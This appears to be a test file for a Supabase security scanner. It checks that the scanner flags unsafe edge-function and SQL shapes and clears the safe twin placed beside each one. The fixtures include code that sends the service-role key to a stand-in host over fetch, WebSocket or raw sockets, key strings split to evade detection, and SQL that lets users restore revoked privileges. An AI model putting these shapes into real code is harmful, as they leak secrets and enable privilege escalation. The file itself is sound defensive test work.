// Ledger round 10 (30 Nov 2026; docs/SECURITY-REVIEW.md "Ledger round 10 (attack on round 9)"). False CLEARs found by
// attacking round 9's code: rows picked in code through a switch, a sort, a .call, a throwing helper or more than one
// name step; a depth cut hiding a project URL in a function that can send a request; the key read back from an rpc
// or a vault table, sent through a socket, put in a global or the environment, or the whole environment handed on;
// functions.invoke with the secret key; a server fill through a view or a partition; DEFAULT from a domain; NULL a
// reader lets through; a default restored after users are moved away from it; readers through dynamic SQL, a call's
// row, an OUT parameter or keys an edge function never names. Each unsafe shape has its nearest safe twin beside it.
// Every case runs in memory (scan) and from disk (scanDir) and the two must agree. All data is synthetic.
import { test } from "node:test";
import assert from "node:assert/strict";
import { scanObj, tmpDir, writeTree, oldVerdict, limitsOf } from "./helpers.mjs";
import { scanDir } from "../src/io/index.mjs";

const disk = (tree, opts = {}) => scanDir(writeTree(tmpDir("rolelock-r10-"), tree), opts);
const sum = (r) => ({ verdict: r.verdict, findings: r.findings.map((f) => `${f.check}:${f.shape}@${f.where}`).sort(), nc: r.notChecked.map((n) => `${n.cause}${n.file ? "@" + n.file : ""}${n.line ? ":" + n.line : ""}${n.detail ? "[" + n.detail + "]" : ""}`).sort() });
async function both(tree, opts = {}) {
  const m = await scanObj(tree, opts);
  const d = await disk(tree, opts);
  assert.deepEqual(sum(m), sum(d), "scan() and scanDir() disagree");
  assert.deepEqual(m.read.ledger, d.read.ledger, "scan() and scanDir() ledgers disagree");
  assert.deepEqual(m.touchPoints, d.touchPoints, "scan() and scanDir() touch points disagree");
  return m;
}
const show = (r) => JSON.stringify(sum(r));
const isClear = (r, label = "") => assert.equal(oldVerdict(r), "CLEAR", `${label} ${show(r)}`);
const notClear = (r, label = "") => assert.notEqual(oldVerdict(r), "CLEAR", `${label} ${show(r)}`);
const isNotChecked = (r, label = "") => assert.equal(oldVerdict(r), "NOT CHECKED", `${label} ${show(r)}`);
const ncWrite = (r, label = "") => assert.ok(oldVerdict(r) !== "CLEAR" && limitsOf(r).some((n) => n.cause === "privileged-write-value-unproven"), `${label} ${show(r)}`);
const hasFinding = (r, check, label = "") => assert.ok(r.verdict === "FINDINGS" && r.findings.some((f) => f.check === check), `${label} ${show(r)}`);

const SB = 'import { createClient } from "npm:@supabase/supabase-js@2";';
const LIB = 'import lib from "npm:some-helper-lib@1";';
const ADMIN = 'const admin = createClient(Deno.env.get("SUPABASE_URL")!, Deno.env.get("SUPABASE_SERVICE_ROLE_KEY")!);';
const GU = `const { data: { user } } = await admin.auth.getUser(req.headers.get("Authorization")!.replace("Bearer ", ""));\n  if (!user) return new Response("sign in", { status: 401 });`;
const M = (n) => `supabase/migrations/2024070${n}000000_m${n}.sql`;

// ---------------------------------------------------------------------------------------------------------------
// C: a row picked in code by a request value

const BOARDS = { [M(1)]: "create table public.boards (id uuid primary key default gen_random_uuid(), owner_id uuid references auth.users, tag text);\nalter table public.boards enable row level security;\n" };
const LIST = `const { data: boards } = await admin.from("boards").select("id, owner_id, tag");`;
const KILL = (v) => `await admin.auth.admin.deleteUser(${v});`;
const relay = (body, auth = "") => ({ ...BOARDS, "supabase/functions/relay/index.ts": `${SB}\n${ADMIN}\nDeno.serve(async (req) => {\n  const tag = new URL(req.url).searchParams.get("tag");\n  ${auth}\n  ${LIST}\n  ${body}\n  return new Response("ok");\n});\n` });
const PICKS = [
  ["two name steps (round 9 residual)", `let hit: any = null;\n  for (const b of boards ?? []) { const a = b.owner_id; const a2 = a; if (b.tag === TAG) hit = { o: a2 }; }\n  if (hit) ${KILL("hit.o")}`],
  ["alias of the element, then a field, pushed (round 9 residual)", `const hits: string[] = [];\n  for (const b of boards ?? []) { const a = b; const c = a.owner_id; if (b.tag === TAG) hits.push(c); }\n  if (hits[0]) ${KILL("hits[0]")}`],
  ["a name assigned in the pass", `let hit: any = null;\n  for (const b of boards ?? []) { let a: any; a = b.owner_id; if (b.tag === TAG) hit = { o: a }; }\n  if (hit) ${KILL("hit.o")}`],
  ["sort comparator", `const sorted = [...(boards ?? [])].sort((a: any, b: any) => (a.tag === TAG ? -1 : b.tag === TAG ? 1 : 0));\n  ${KILL("sorted[0].owner_id")}`],
  ["find through .call", `const b: any = Array.prototype.find.call(boards ?? [], (x: any) => x.tag === TAG);\n  if (b) ${KILL("b.owner_id")}`],
  ["switch on the element", `let o: any = null;\n  for (const b of boards ?? []) { switch (b.tag) { case TAG: o = b.owner_id; break; } }\n  if (o) ${KILL("o")}`],
  ["switch (true) case test", `let o: any = null;\n  for (const b of boards ?? []) { switch (true) { case b.tag === TAG: o = { v: b.owner_id }; } }\n  if (o) ${KILL("o.v")}`],
  ["secret-key call inside a switch case", `for (const b of boards ?? []) { switch (b.tag) { case TAG: ${KILL("b.owner_id")} } }`],
  ["a helper that throws inside try", `const need = (x: any, t: any) => { if (x.tag !== t) throw new Error("no"); };\n  let o: any = null;\n  for (const b of boards ?? []) { try { need(b, TAG); o = b.owner_id; break; } catch { /* next */ } }\n  if (o) ${KILL("o")}`],
  ["an exit nested under the test", `let o: any = null;\n  for (const b of boards ?? []) { if (b.tag !== TAG) { console.log("skip"); if (b.id) continue; } o = b.owner_id; break; }\n  if (o) ${KILL("o")}`],
];

test("pick: a row picked through more name steps, a switch, a sort, .call, a throwing helper or a nested exit carries the request value", async () => {
  for (const [label, body] of PICKS) hasFinding(await both(relay(body.replaceAll("TAG", "tag"))), "c", label);
});
test("CONTROL pick: the same shapes picked by the caller's own id stay CLEAR", async () => {
  for (const [label, body] of PICKS) isClear(await both(relay(body.replaceAll("TAG", "user.id"), GU)), label);
});

// ---------------------------------------------------------------------------------------------------------------
// E5: a depth cut in a function that can send a request keeps its reading limit

const chain = (start) => {
  let s = `const k0 = ${start};\n`;
  for (let i = 1; i <= 70; i++) s += `  const k${i} = k${i - 1};\n`;
  return s;
};
const raw = (body) => ({ "supabase/functions/f/index.ts": `Deno.serve(async (req) => {\n  const body = await req.json();\n  ${body}\n  return new Response("ok");\n});\n` });
const KEYP = '["ey", "JhbGciOiJIUzI1", "NiIsInR5cCI6Ik", "pXVCJ9.eyJyb2xl", "Ijoic2VydmljZV9", "yb2xlIn0.c2lnbm", "F0dXJl"].join("")';
const HOSTP = '"https://abcdefgh" + ".su" + "pab" + "ase.co"';

test("E5: a project URL and a key written in pieces behind a depth cut, sent by fetch, keep analysis-depth", async () => {
  isNotChecked(await both(raw(`${chain(`${HOSTP} + "/rest" + "/v1/profiles?id=eq." + body.id + "&apikey=" + ${KEYP}`)}  await fetch(k70, { method: "DELETE" });`)), "key in the query");
});
test("CONTROL E5: a deep chain in a function with no way to send a request is still CLEAR", async () => {
  isClear(await both(raw(`${chain("String(body.n)")}  console.log(k70.length);`)), "no request");
});

// ---------------------------------------------------------------------------------------------------------------
// BUG-3 and T3: the key read back from the database, or leaving through another door

const edge = (body, head = "", name = "f") => ({ [`supabase/functions/${name}/index.ts`]: `${SB}\n${head}\n${ADMIN}\nDeno.serve(async (req) => {\n  const body = await req.json();\n  ${body}\n  return new Response("ok");\n});\n` });
const SETTINGS = { [M(2)]: "create table public.settings (k text primary key, v text);\nalter table public.settings enable row level security;\ncreate table public.notes (k text primary key, v text);\nalter table public.notes enable row level security;\n" };
const KEY = 'const KEY = Deno.env.get("SUPABASE_SERVICE_ROLE_KEY")!;';

test("BUG-3: an rpc result, a vault row or a settings row sent in a header to another host is not CLEAR", async () => {
  for (const [label, read, v] of [
    ["rpc", `const { data: k } = await admin.rpc("get_service_key");`, "k"],
    ["vault", `const { data: s } = await admin.schema("vault").from("decrypted_secrets").select("decrypted_secret").eq("name", "service_role").single();`, "s!.decrypted_secret"],
    ["settings table", `const { data: s } = await admin.from("settings").select("v").eq("k", "sr").single();`, "s!.v"],
  ]) notClear(await both({ ...SETTINGS, ...edge(`${read}\n  await fetch("https://ops.example.test/purge/" + body.id, { method: "POST", headers: { Authorization: "Bearer " + ${v} } });`) }), label);
});
test("CONTROL BUG-3: a plain table's row sent in a header to another host, with the key only in createClient, stays CLEAR", async () => {
  isClear(await both({ ...SETTINGS, ...edge(`const { data: s } = await admin.from("notes").select("v").eq("k", "a").single();\n  await fetch("https://ops.example.test/purge/" + body.id, { method: "POST", headers: { "X-Tag": s!.v } });`) }));
});

test("T3: the key through a WebSocket, an EventSource, Deno.connect, a global, Deno.env.set, or the whole environment handed to a library", async () => {
  for (const [label, body, head] of [
    ["WebSocket", `${KEY}\n  const ws = new WebSocket("wss://ops.example.test/s?k=" + KEY + "&id=" + body.id);\n  ws.onopen = () => ws.close();`],
    ["EventSource", `${KEY}\n  new EventSource("https://ops.example.test/s?k=" + KEY + "&id=" + body.id);`],
    ["Deno.connect", `${KEY}\n  const c = await Deno.connect({ hostname: "ops.example.test", port: 9000 });\n  await c.write(new TextEncoder().encode(KEY + " " + body.id));\n  c.close();`],
    ["globalThis", `(globalThis as any).__k = Deno.env.get("SUPABASE_SERVICE_ROLE_KEY");\n  await lib.purge(body.id);`, LIB],
    ["Deno.env.set", `Deno.env.set("LIB_TOKEN", Deno.env.get("SUPABASE_SERVICE_ROLE_KEY")!);\n  await lib.purge(body.id);`, LIB],
    ["Deno.env.toObject()", `await lib.purge(Deno.env.toObject(), body.id);`, LIB],
    ["Deno.env", `await lib.purge(Deno.env, body.id);`, LIB],
  ]) isNotChecked(await both(edge(body, head)), label);
});
test("CONTROL T3: the same doors without the key stay CLEAR", async () => {
  for (const [label, body, head] of [
    ["WebSocket", `const ws = new WebSocket("wss://ops.example.test/s?id=" + body.id);\n  ws.onopen = () => ws.close();`],
    ["EventSource", `new EventSource("https://ops.example.test/s?id=" + body.id);`],
    ["Deno.connect", `const c = await Deno.connect({ hostname: "ops.example.test", port: 9000 });\n  await c.write(new TextEncoder().encode(body.id));\n  c.close();`],
    ["library", `await lib.purge(body.id);`, LIB],
    ["one env value", `await lib.purge(Deno.env.get("LIB_TOKEN"), body.id);`, LIB],
  ]) isClear(await both(edge(body, head)), label);
});

const SERVICE_ONLY = `if (req.headers.get("Authorization") !== "Bearer " + Deno.env.get("SUPABASE_SERVICE_ROLE_KEY")) return new Response("no", { status: 403 });\n  await admin.auth.admin.deleteUser(body.id);`;
test("functions.invoke on the secret-key client, with a request id, toward a function that trusts the service key, is not CLEAR", async () => {
  notClear(await both({ ...edge(`await admin.functions.invoke("hard-delete", { body: { id: body.id } });`, "", "gate"), ...edge(SERVICE_ONLY, "", "hard-delete") }));
  isClear(await both(edge(SERVICE_ONLY, "", "hard-delete")), "the service-only function alone");
});

// ---------------------------------------------------------------------------------------------------------------
// BUG-1: a returned column filled through a view's base table or a partition

const fill = `create function public.fill_holder() returns trigger language plpgsql security definer set search_path = public as $$
begin new.holder := (select id from auth.users u where u.email = new.email); return new; end $$;
`;
const W = `const { data: row } = await admin.from("passes").insert({ email: body.email }).select("holder").single();\n  await admin.auth.admin.deleteUser(row!.holder);`;
const VIEW = (trig) => ({ [M(3)]: `create table public.passes_base (id uuid primary key default gen_random_uuid(), email text, holder uuid, note text);
alter table public.passes_base enable row level security;
${trig ? fill + "create trigger t before insert on public.passes_base for each row execute function public.fill_holder();\n" : ""}create view public.passes as select * from public.passes_base;
`, ...edge(W) });
const PART = (trig) => ({ [M(3)]: `create table public.passes (id uuid default gen_random_uuid(), email text, holder uuid, note text, made date not null default current_date) partition by range (made);
create table public.passes_all partition of public.passes for values from (minvalue) to (maxvalue);
${trig ? fill + "create trigger t before insert on public.passes_all for each row execute function public.fill_holder();\n" : ""}` , ...edge(W) });
test("BUG-1: a BEFORE trigger on a view's base table or on a partition fills the returned column from the payload", async () => {
  hasFinding(await both(VIEW(true)), "c", "view");
  hasFinding(await both(PART(true)), "c", "partition");
});
test("CONTROL BUG-1: the same view and partition with no trigger stay CLEAR", async () => {
  isClear(await both(VIEW(false)), "view");
  isClear(await both(PART(false)), "partition");
});

// ---------------------------------------------------------------------------------------------------------------
// B: DEFAULT from a domain, NULL a reader lets through, a default restored after users are moved away from it

const PROF = (cols, signupCols, signupVals) => `create table public.profiles (id uuid primary key references auth.users on delete cascade, display_name text, role text not null default 'user'${cols});
alter table public.profiles enable row level security;
create policy "own row read" on public.profiles for select to authenticated using (id = auth.uid());
revoke insert, update on public.profiles from authenticated, anon;
create table public.vault (id uuid primary key, body text);
alter table public.vault enable row level security;
create function public.handle_new_user() returns trigger language plpgsql security definer set search_path = public as $$
begin insert into public.profiles (${signupCols}) values (${signupVals}); return new; end $$;
create trigger on_auth_user_created after insert on auth.users for each row execute function public.handle_new_user();
`;
const RESET = (set) => `create function public.reset_me() returns void language plpgsql security definer set search_path = public as $$
begin update public.profiles set ${set} where id = auth.uid(); end $$;
grant execute on function public.reset_me() to authenticated;
`;
const GATE = (cond) => `create policy l on public.vault for select to authenticated using (exists (select 1 from public.profiles where id = auth.uid() and ${cond}));\n`;
const SPEND = `create function public.spend() returns void language plpgsql security definer set search_path = public as $$
begin update public.profiles set credits = credits - 10 where id = auth.uid() and credits >= 10; end $$;
`;
const BAN = `create function public.ban(target uuid) returns void language plpgsql security definer set search_path = public as $$
begin
  if not exists (select 1 from public.profiles where id = auth.uid() and role = 'admin') then raise exception 'no'; end if;
  update public.profiles set account_status = 'suspended' where id = target;
end $$;
`;

test("DEFAULT: a column with no default of its own takes its domain's default, which is not proven", async () => {
  ncWrite(await both({ [M(1)]: "create domain public.tier_t as text default 'staff';\n" + PROF(", tier public.tier_t", "id, tier", "new.id, 'basic'") + GATE("tier = 'staff'") + RESET("tier = default") }), "create domain default");
  ncWrite(await both({ [M(1)]: "create domain public.tier_t as text;\n" + PROF(", tier public.tier_t", "id, tier", "new.id, 'basic'") + GATE("tier = 'staff'") + RESET("tier = default"), [M(2)]: "alter domain public.tier_t set default 'staff';\n" }), "alter domain default");
});
test("NULL: written where a reader lets NULL through (coalesce, IS DISTINCT FROM, CASE ... IS NULL, IS NULL OR) is not CLEAR", async () => {
  for (const g of ["coalesce(tier, 'pro') = 'pro'", "tier is distinct from 'free'", "case when tier is null then true else tier = 'pro' end", "(tier is null or tier = 'pro')"]) {
    ncWrite(await both({ [M(1)]: PROF(", tier text default 'free'", "id, tier", "new.id, 'free'") + GATE(g) + RESET("tier = null") }), g);
  }
  ncWrite(await both({ [M(1)]: PROF(", tier text", "id, tier", "new.id, 'free'") + GATE("coalesce(tier, 'pro') = 'pro'") + RESET("tier = default") }), "DEFAULT that is NULL");
});
test("CONTROL NULL: the same NULL writes where every reader asks for a value stay CLEAR", async () => {
  isClear(await both({ [M(1)]: PROF(", tier text default 'free'", "id, tier", "new.id, 'free'") + GATE("tier = 'pro'") + RESET("tier = null") }), "literal null");
  isClear(await both({ [M(1)]: PROF(", tier text", "id, tier", "new.id, 'free'") + GATE("tier = 'pro'") + RESET("tier = default") }), "default null");
});
test("restore: the default written back after another function moves users away from it (spent credits, a suspension) is not CLEAR", async () => {
  ncWrite(await both({ [M(1)]: PROF(", credits int not null default 100", "id", "new.id") + GATE("credits > 0") + SPEND + RESET("credits = 100") }), "credits = 100");
  ncWrite(await both({ [M(1)]: PROF(", account_status text not null default 'ok'", "id", "new.id") + GATE("account_status = 'ok'") + BAN + RESET("account_status = default") }), "status = default");
  ncWrite(await both({ [M(1)]: PROF(", account_status text not null default 'ok'", "id", "new.id") + GATE("account_status = 'ok'") + BAN + RESET("account_status = 'ok'") }), "status = 'ok'");
});
test("CONTROL restore: a lower value, or the default when nothing moves users away from it, stays CLEAR", async () => {
  isClear(await both({ [M(1)]: PROF(", credits int not null default 100", "id", "new.id") + GATE("credits > 0") + SPEND + RESET("credits = 0") }), "credits = 0");
  isClear(await both({ [M(1)]: PROF(", account_status text not null default 'ok'", "id", "new.id") + GATE("account_status = 'ok'") + RESET("account_status = default") }), "nothing moves it");
});

// ---------------------------------------------------------------------------------------------------------------
// B readers: dynamic SQL, a field of a call's row, an OUT parameter, keys an edge function never names

const JOIN = PROF("", "id", "new.id") + `create function public.join_members() returns void language plpgsql security definer set search_path = public as $$
begin update public.profiles set role = 'member' where id = auth.uid(); end $$;
`;
test("readers: EXECUTE ... INTO, (fn()).col and an OUT parameter decide on the column, so a 'member' write is not CLEAR", async () => {
  ncWrite(await both({ [M(1)]: JOIN + `create function public.can_read() returns boolean language plpgsql stable security definer set search_path = public as $$
declare v text;
begin execute 'select role from public.profiles where id = $1' into v using auth.uid(); return v = 'member'; end $$;
create policy r on public.vault for select to authenticated using (public.can_read());
` }), "execute into");
  ncWrite(await both({ [M(1)]: JOIN + `create function public.me() returns public.profiles language sql stable security definer set search_path = public as $$ select * from public.profiles where id = auth.uid() $$;
create policy r on public.vault for select to authenticated using ((public.me()).role = 'member');
` }), "(me()).role");
  ncWrite(await both({ [M(1)]: JOIN + `create function public.my_role(out r text) language plpgsql stable security definer set search_path = public as $$ begin select role into r from public.profiles where id = auth.uid(); end $$;
create policy r on public.vault for select to authenticated using (public.my_role() = 'member');
` }), "out parameter");
});
test("CONTROL readers: the same shapes reading another column leave the 'member' write CLEAR", async () => {
  isClear(await both({ [M(1)]: JOIN + `create function public.me() returns public.profiles language sql stable security definer set search_path = public as $$ select * from public.profiles where id = auth.uid() $$;
create policy r on public.vault for select to authenticated using ((public.me()).display_name = 'x');
` }), "(me()).display_name");
  isClear(await both({ [M(1)]: JOIN + `create function public.my_name(out r text) language plpgsql stable security definer set search_path = public as $$ begin select display_name into r from public.profiles where id = auth.uid(); end $$;
create policy r on public.vault for select to authenticated using (public.my_name() = 'member');
` }), "out parameter, other column");
});

const edgeReader = (dec) => ({ [M(1)]: JOIN + "grant execute on function public.join_members() to authenticated;\n", "supabase/functions/vip/index.ts": `${SB}
${ADMIN}
Deno.serve(async (req) => {
  ${GU}
  const { data: p } = await admin.from("profiles").select("*").eq("id", user.id).single();
  if (!(${dec})) return new Response("no", { status: 403 });
  const { data } = await admin.from("vault").select("body");
  return new Response(JSON.stringify(data));
});
` });
test("edge readers: Object.entries, JSON.stringify(...).includes and a built key decide on any column", async () => {
  ncWrite(await both(edgeReader('Object.entries(p ?? {}).some(([k, v]) => k.startsWith("ro") && v === "member")')), "entries");
  ncWrite(await both(edgeReader("JSON.stringify(p).includes('\"member\"')")), "stringify");
  ncWrite(await both(edgeReader('(p as any)["ro" + "le"] === "member"')), "built key");
});
test("CONTROL edge readers: a row only shown, or a decision on another column, leaves the write CLEAR", async () => {
  isClear(await both(edgeReader('p?.display_name === "x"')), "other column");
});

// ---------------------------------------------------------------------------------------------------------------
// Second wave: variants of the round-10 fixes (a throwing helper whose value is used, ATTACH PARTITION, a network
// door or the global object taken as a value)

const PICKS2 = [
  ["a throwing helper whose value is kept", `const need = (x: any, t: any) => { if (x.tag !== t) throw new Error("no"); return true; };\n  let o: any = null;\n  for (const b of boards ?? []) { try { const ok = need(b, TAG); o = b.owner_id; break; } catch { /* next */ } }\n  if (o) ${KILL("o")}`],
  ["a throwing helper's result read", `const must = (x: any, t: any) => { if (x.tag !== t) throw new Error("no"); return x; };\n  let o: any = null;\n  for (const b of boards ?? []) { try { o = must(b, TAG).owner_id; break; } catch { /* next */ } }\n  if (o) ${KILL("o")}`],
];
test("pick (second wave): a throwing helper inside try whose value is used still carries the request value", async () => {
  for (const [label, body] of PICKS2) hasFinding(await both(relay(body.replaceAll("TAG", "tag"))), "c", label);
});
test("CONTROL pick (second wave): the same helpers given the caller's own id stay CLEAR", async () => {
  for (const [label, body] of PICKS2) isClear(await both(relay(body.replaceAll("TAG", "user.id"), GU)), label);
});

const ATTACH = (trig) => ({ [M(3)]: `create table public.passes (id uuid default gen_random_uuid(), email text, holder uuid, note text, made date not null default current_date) partition by range (made);
create table public.passes_all (id uuid default gen_random_uuid(), email text, holder uuid, note text, made date not null default current_date);
alter table public.passes attach partition public.passes_all for values from (minvalue) to (maxvalue);
${trig ? fill + "create trigger t before insert on public.passes_all for each row execute function public.fill_holder();\n" : ""}`, ...edge(W) });
test("BUG-1 (second wave): a BEFORE trigger on a partition attached by ALTER TABLE fills the returned column", async () => {
  hasFinding(await both(ATTACH(true)), "c", "attach partition");
});
test("CONTROL BUG-1 (second wave): the attached partition with no trigger stays CLEAR", async () => {
  isClear(await both(ATTACH(false)), "attach partition");
});

test("T3 (second wave): WebSocket taken as a value, or the key handed to a call with the global object, is not CLEAR", async () => {
  notClear(await both(edge(`${KEY}\n  const Wx = WebSocket;\n  const ws = new Wx("wss://ops.example.test/s?k=" + KEY + "&id=" + body.id);\n  ws.onopen = () => ws.close();`)), "socket alias");
  notClear(await both(edge(`Object.assign(globalThis, { k: Deno.env.get("SUPABASE_SERVICE_ROLE_KEY") });\n  await lib.purge(body.id);`, LIB)), "Object.assign(globalThis)");
});
test("CONTROL T3 (second wave): the same alias and global write without the key stay CLEAR", async () => {
  isClear(await both(edge(`const Wx = WebSocket;\n  const ws = new Wx("wss://ops.example.test/s?id=" + body.id);\n  ws.onopen = () => ws.close();`)), "socket alias");
  isClear(await both(edge(`Object.assign(globalThis, { k: "x" });\n  await lib.purge(body.id);`, LIB)), "Object.assign(globalThis)");
});
